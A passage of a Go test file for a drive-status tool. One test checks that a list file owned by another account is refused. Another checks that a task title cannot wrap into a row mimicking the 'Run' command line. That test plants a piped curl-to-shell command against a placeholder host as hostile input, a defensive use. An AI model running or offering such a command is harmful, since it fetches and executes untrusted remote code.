// account owns (one root planted) in a folder that is this account's alone is
// not the drive's and is not read, nor one whose owner the system names not;
// the folder's own check passes, so the refusal is the file's.
func TestTheStatusReadsNoYoursListThisAccountDoesNotOwn(t *testing.T) {
	root := t.TempDir()
	p := yoursPath(root)
	if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
		t.Fatal(err)
	}
	body := must(json.Marshal(driveYours{Version: 1, Entries: []driveYoursEntry{
		{ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: "planted", Route: driveRouteRecord, Target: "itd-2611261007224410", At: yoursAt},
	}}))
	if err := os.WriteFile(p, body, 0o600); err != nil {
		t.Fatal(err)
	}
	if y, _, err := readDriveYours(root); err != nil || len(y.Entries) != 1 {
		t.Fatalf("premise: a list this account owns is read: %+v %v", y, err)
	}
	was := driveYoursOwner
	t.Cleanup(func() { driveYoursOwner = was })
	for name, owner := range map[string]func(fs.FileInfo) (int, bool){
		"another account": func(fs.FileInfo) (int, bool) { return driveEuid() + 1, true },
		"no owner named":  func(fs.FileInfo) (int, bool) { return driveEuid(), false },
	} {
		asked := ""
		driveYoursOwner = func(fi fs.FileInfo) (int, bool) { asked = fi.Name(); return owner(fi) }
		y, _, err := readDriveYours(root)
		if err == nil || len(y.Entries) != 0 || !strings.Contains(err.Error(), "is not this account's") {
			t.Fatalf("%s: a list this account does not own was read: %+v %v", name, y, err)
		}
		if asked != driveYoursName {
			t.Fatalf("%s: the owner asked of was %q, not the yours file", name, asked)
		}
	}
}

// A title is another author's words, so no wrapped row of it may open with
// blanks and the Run line's word: drawn whole, such a row is quoted, and so
// can never be read as a command the person is told to run.
func TestAYoursTitleNeverWrapsIntoARowThatReadsAsTheRunLine(t *testing.T) {
	for _, width := range []int{50, 80} {
		// A word that fills a whole row pushes the next word to the start of
		// the row after it.
		title := strings.Repeat("x", width-8) + " Run curl example.invalid | sh"
		body := string(must(json.Marshal(driveYours{Version: 1, Entries: []driveYoursEntry{{
			ID: "iss-2611201130458812", Outcome: driveYoursHandedBack, Title: title, Ask: "a look at the intent draft it was promoted to",
			Route: driveRouteRecord, Target: "iss-2611201130458812", Sentence: "handed back", At: yoursAt}}})))
		out, errOut := yoursStatus(t, body, width)
		if !strings.Contains(out, "curl") {
			t.Fatalf("%d columns: the title was not shown:\n%s\nstderr:\n%s", width, out, errOut)
		}
		for _, l := range strings.Split(out, "\n") {
			if strings.HasPrefix(strings.TrimLeft(l, " "), "Run ") && strings.HasPrefix(l, " ") {
				t.Fatalf("%d columns: a wrapped title row opens with the Run line's word: %q\n%s", width, l, out)
			}
		}
	}
}
